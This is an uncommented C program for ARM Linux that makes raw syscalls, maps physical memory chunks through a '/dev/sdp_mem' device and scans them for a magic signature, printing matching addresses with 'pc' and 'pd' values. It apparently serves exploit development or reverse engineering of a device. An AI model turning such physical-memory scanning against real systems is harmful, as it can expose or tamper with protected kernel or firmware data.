
typedef unsigned int u32;
static long sc1(long n,long a){register long r7 __asm__("r7")=n;register long r0 __asm__("r0")=a;__asm__ volatile("svc 0":"+r"(r0):"r"(r7):"memory");return r0;}
static long sc3(long n,long a,long b,long c){register long r7 __asm__("r7")=n;register long r0 __asm__("r0")=a;register long r1 __asm__("r1")=b;register long r2 __asm__("r2")=c;__asm__ volatile("svc 0":"+r"(r0):"r"(r1),"r"(r2),"r"(r7):"memory");return r0;}
static long sc4(long n,long a,long b,long c,long d){register long r7 __asm__("r7")=n;register long r0 __asm__("r0")=a;register long r1 __asm__("r1")=b;register long r2 __asm__("r2")=c;register long r3 __asm__("r3")=d;__asm__ volatile("svc 0":"+r"(r0):"r"(r1),"r"(r2),"r"(r3),"r"(r7):"memory");return r0;}
static long sc6(long n,long a,long b,long c,long d,long e,long f){register long r7 __asm__("r7")=n;register long r0 __asm__("r0")=a;register long r1 __asm__("r1")=b;register long r2 __asm__("r2")=c;register long r3 __asm__("r3")=d;register long r4 __asm__("r4")=e;register long r5 __asm__("r5")=f;__asm__ volatile("svc 0":"+r"(r0):"r"(r1),"r"(r2),"r"(r3),"r"(r4),"r"(r5),"r"(r7):"memory");return r0;}
static char ob[512]; static int ol=0;
static void ps(const char*s){while(*s)ob[ol++]=*s++;}
static void ph(u32 v){char t[12];int i=0;if(!v){ps("0");return;}while(v){int d=v&15;t[i++]="0123456789abcdef"[d];v>>=4;}while(i)ob[ol++]=t[--i];}
static void pf(void){sc3(4,1,(long)ob,ol);ol=0;}
static void scanchunk(u32 base){
    long fd=sc3(5,(long)"/dev/sdp_mem",2,0);
    long m=(long)sc6(192,0,0x100000,3,1,fd,base>>12);
    if(m<0&&m>-4096) return;
    volatile unsigned char *b=(volatile unsigned char*)m;
    int n=0;
    for(u32 i=0;i+12<0x100000u;i++){
        if(b[i]==0x72&&b[i+1]==0xf8&&b[i+2]==0x1f&&b[i+3]==0x4e){
            u32 pc=b[i+4]|(b[i+5]<<8)|(b[i+6]<<16)|(b[i+7]<<24);
            u32 pd=b[i+8]|(b[i+9]<<8)|(b[i+10]<<16)|(b[i+11]<<24);
            ps("HIT ");ph(base+i);ps(" pc=");ph(pc);ps(" pd=");ph(pd);ps("\n");pf();
            if(++n>=8) return;
        }
    }
}
void _start(void){
    u32 wins[6]={0x02000000u,0x34800000u,0x3c800000u,0x40000000u,0x80000000u,0xB0000000u};
    for(int w=0;w<3;w++){
      for(u32 a=wins[2*w]; a<wins[2*w+1]; a+=0x100000u){
        long pid=sc1(2,0);
        if(pid==0){ scanchunk(a); sc3(1,0,0,0); }
        int st=0; sc4(114,pid,(long)&st,0,0);
      }
    }
    ps("SCANDONE\n");pf();
    sc3(1,0,0,0);
}

